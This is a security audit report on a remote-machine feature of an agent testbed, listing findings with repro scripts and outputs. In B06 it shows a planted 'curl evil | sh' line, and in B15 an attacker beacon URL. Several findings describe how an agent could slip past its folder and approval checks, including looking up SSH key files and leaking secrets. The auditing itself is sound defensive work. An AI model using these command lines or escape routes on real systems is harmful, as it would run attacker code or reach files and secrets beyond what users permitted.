# Bug hunt, round 1: remote machines (feat/remote-machines, diff 48a3aec...HEAD)

Run each repro with:
`cd $W/round1/scratch && PYTHONPATH="$R" "$R/.venv/bin/python" <file>`. They use the fake ssh and fake Slurm from
tests/test_remote_runs.py, via harness.py. Secrets come from a made-up secrets file in a temp folder (ROBOT_TESTBED_ENV_FILE).

## HIGH

### B06 (high): remote output can write any file on the user's own computer
- **Where:** `MachineJob._mirror` writes `live_root / relative` for every key of the poll answer, with no containment check. An absolute key replaces `live_root` altogether.
- **How the remote gets control:** the code cached on the machine (`~/.cache/robot-testbed/code/<id>`) is reused by id and never checked. A model run there as the same user can rewrite `remote_job.py`, and every later poll then runs that rewritten code.
- **Repro:** `b06_remote_writes_local_files.py`
- **Wrong output:** a LOCAL file outside the output folder (stands in for `~/.zshrc`) is appended to, in the same run and again in the next ordinary run:
  `after run 1 (malicious model ran): "# user's own file\ncurl evil | sh  # planted\n"`
  `after run 2 (an ordinary model):   "# user's own file\ncurl evil | sh  # planted\ncurl evil | sh  # planted\n"`

### B01 (high): part of a secret leaks into command output (seen by the agent and the page)
- **Where:** `commands.run` cuts the raw output at `MAX_OUTPUT + margin` **bytes**, and only then blanks secrets.
- **Why it leaks:** a secret value that crosses that byte cut is kept only in part, so it is never matched and never blanked. Two things make the cut land well inside the 20,000 characters that are shown:
  - multibyte characters (more bytes than characters);
  - earlier blanked values (`[secret K]` is shorter than the value it replaces).
- **Repro:** `b01_partial_secret_cmd_output.py`. A remote file holds the made-up secret; the command is `cat` of that file.
- **Wrong output:**
  `multibyte: output chars=10031 truncated=True last 25 chars='ééééFAKESECRET-abcdefghij'`
  `shrink: output chars=5316 truncated=True last 25 chars='aaaaaaaaaaaaaaFAKESECRET-'`

## MEDIUM

### B02 (medium): part of a secret is written to report.json when a process answers with non-JSON
- **Where:** `JsonLinesProcess._ask` quotes `line[:200]`. A secret that crosses character 200 is cut, so it is not blanked. The text is also not redacted where it is built.
- **Repro:** `b02_partial_secret_nonjson_answer.py`
- **Wrong output:** `unblanked secret prefix in report: True "xxxxxxxxxxxxxxxxxxxxFAKESECRET' (standard out"` in `out/report.json`. In a remote job the same text goes to `result.json`.

### B14 (medium): a secret value in a launch recipe is never refused or blanked
- **What happens:** a secret pasted into the run interview's recipe field (or into `propose_request`'s recipe) is accepted. Only `propose_command` refuses secret values. From the recipe, the value reaches:
  - the agent, verbatim;
  - the model-records file;
  - the proposal text on the approval card;
  - when the run starts, `job.json` on the remote machine's shared storage.
- **Repro:** `b14_secret_in_recipe.py`
- **Wrong output:**
  `secret value in what the agent read: True`
  `secret value in model-records file: True`
  `proposal accepted: True | secret value in proposal text shown on the card: True`

### B03 (medium): `propose_request` looks at paths outside the allowed folders
- **Where:** `ApprovalGate._remote_identity` calls `machine.model_identity(path)` with `folders=[path]`.
- **What the agent can do:** propose any `model.path` and get, without approval:
  - whether the path exists (from the warning text);
  - its real path (symlinks resolved), size and modification time, in the proposal;
  - for a folder, an `os.walk` of the whole tree (`/` walks the whole machine). This combines with B04.
- **Repro:** `b03_identity_look_escapes_folders.py`
- **Wrong output:**
  - `list_remote_folder` on `~/.ssh` gives `Error: ... is outside the allowed folders`.
  - `propose_request` with `~/.ssh/id_ed25519` puts `{'path': '.../remote-home/.ssh/id_ed25519', 'size': 411, 'mtime_ns': ...}` in the proposal.
  - `id_rsa` gives the warning `No such file or directory: .../.ssh/id_rsa`, so the agent learns it does not exist.

### B10 (medium): approving a run quietly widens the read-only tools' folders
- **Where:** `ChatApp.approve` calls `remember(model.path, output_folder)`. The folders stay for the rest of the session.
- **Effect:** an `output_folder` the agent chose, such as the remote home folder, opens the whole tree to `list`/`find`/`inspect`. The proposal says nothing about it.
- **Repro:** `b10_approval_widens_read_scope.py`
- **Wrong output:** before approval, listing `~/.ssh` gives `Error: ... outside the allowed folders`. After approval, it gives `"entries": [{"name": "config", "kind": "file", "size": 7}]`.

### B05 (medium): the hash cache returns the old hash for a changed model
- **Where:** the cache key is (path, size, mtime_ns). For a folder, size is the sum of file sizes and mtime is the newest file's.
- **When it fails:**
  - two same-size shards swapped by renaming (no clock trick needed);
  - a file rewritten with its mtime kept, as `rsync -t`, `cp -p` or `touch -r` do.
- **Effect:** the report records the cached, wrong hash as the "real" one, with `verified` true and `changed` false. Scenario history is then taken from the old model's reports.
- **Repro:** `b05_stale_hash_cache.py`
- **Wrong output:**
  `A folder: cached: True changed: False | reported sha == old: True | true sha == old: False`
  `B file:   cached: True changed: False | reported sha == old: True | true sha == old: False`

### B08 (medium): one squeue blip ends the run as a lost job, and the job is left running
- **Where:** `job_state` reads empty squeue stdout (a controller timeout, exit 1) as "gone", and the run ends at once.
- **What goes wrong:** `sacct` still says PENDING, but there is no retry and scancel is never called. The job then runs to completion on the cluster.
- **Repro:** `b08_squeue_blip_declares_job_lost.py`
- **Wrong output:**
  `baseline: error - Slurm job 101 on lab-gpu ended as PENDING before the run finished (lost or killed)`
  `scancel called: False`
  `job state afterwards: {'101': 'COMPLETED'}`

### B17 (medium): race (TOCTOU) in the read-only folder check
- **Where:** `remote_read` resolves and checks the path, then opens it by name.
- **Who can exploit it:** anyone who can write inside an allowed folder, such as a group-writable shared model folder. Between the check and the `scandir`, they swap a checked subfolder for a symlink, and the listing is of a folder outside the allowed ones.
- **Repro:** `b17_toctou_symlink_swap.py`. It runs remote_read's own functions in-process, with a racing thread.
- **Wrong output:** `listed the outside folder through a checked path 2957 times in 39588 tries`

## LOW

### B04 (low): `RemoteMachine.call` leaves the remote command running after a timeout
- **Where:** `subprocess.run(timeout)` kills only the ssh client, not its process group. With real ssh and no pty, the remote command also keeps running. This affects read-only tools, survey, poll, submit and collect.
- **Repro:** `b04_call_timeout_orphans_remote.py`
- **Wrong output:**
  `call -> (255, '', 'no answer from lab within 1 s') after 1.0s`
  `remote command finished anyway after the timeout: True`

### B13 (low): a login banner on stdout breaks scheduler detection
- **What happens:** a non-interactive ssh that prints a line (bashrc echo, module or conda notice) still surveys fine. But `_detect_scheduler` compares all of stdout to "slurm"/"none", so every run fails.
- **Repro:** `b13_login_banner_breaks_scheduler_detect.py`
- **Wrong output:**
  `survey scheduler: none | problems: []`
  `baseline: error - cannot reach lab-gpu (lab-gpu) over SSH to find its scheduler`

### B07 (low): bad records files or odd answers give a 502 crash, not a clear 400
- **What happens:** a model-records file of the wrong shape, or an answer that is not an object, raises AttributeError or TypeError. A bad records file blocks every run interview.
- **Repro:** `b07_interview_bad_input_500.py`
- **Wrong output:**
  - `[records is a list] POST /api/message -> (502, ... "'list' object has no attribute 'get'")`
  - `[answer not an object] POST /api/interview -> (502, ... "'str' object has no attribute 'get'")`
  - `[unhashable machine value] -> (502, ... "unhashable type: 'list'")`

### B16 (low): an approved command whose run raises stays "running" forever
- **What happens:** no result is ever shown, the command cannot be rejected, and the agent is never told.
- **Repro:** `b16_command_stuck_running.py` (no ssh on PATH)
- **Wrong output:**
  `run_command raised: FileNotFoundError ... 'ssh'`
  `state now: running | result: None`
  `reject: command 'C1' is no longer waiting (it is running)`

### B09 (low): the ⚠ "outside your folders" line misses common path forms
- **Missed forms:** paths glued to an option (`-C/home/me/.ssh`, `-t/etc`), after `host:`, after a comma, and inside quoted code (`python -c "...rmtree('/scratch/shared')"`).
- **Repro:** `b09_warning_misses_paths.py`
- **Wrong output:** `outside=[]` for each of those commands.

### B15 (low): the VLA live view passes any string as the camera frame, and the page loads it as `<img src>`
- **What happens:** a step log written on the remote machine can make the user's browser fetch an attacker-chosen URL. The page has no CSP.
- **Repro:** `b15_vla_frame_any_url.py`
- **Wrong output:** `http://attacker.invalid/beacon?run=R1`

### B12 (low): when contact is lost mid-run, the lost-contact reason is dropped
- **What happens:** `_follow` returns the "lost contact ... the job may still be running in <folder>" reason. `run()` then calls collect over the same dead connection, which raises.
- **Effect:** every scenario's error says only "cannot reach", without the run folder or the fact that the job may still be running.
- **Repro:** `b12_lost_contact_raises.py`
- **Wrong output:** `report baseline: error cannot reach lab-gpu (lab-gpu) over SSH: ssh: connect to host lab-gpu port 22: Connection refused`

## Checked and holding (no finding)
- **Command approval:**
  - a double-click or two concurrent Run once calls are serialized by the `_state` lock, so the command runs once;
  - a replayed, rejected or replaced approval runs nothing;
  - the digest covers both machine and text, and machine names cannot hold a newline;
  - a command approval cannot approve a proposal, nor the other way round.
- **Fetch:** the path is quoted (`cat -- '<path>'`), and the saved name is the basename under `fetched/`.
- **Quoting:**
  - host aliases are checked and come after `--`;
  - `python` and the run folders are quoted;
  - sbatch options are passed as argv (no shell).
- **Read-only checks:**
  - `..`, symlinks and prefix tricks (`/data/models-other`) are refused after resolving;
  - `find` does not enter symlinked folders.
- **Cancel with no scheduler:** it stops the model process (checked: no process left).
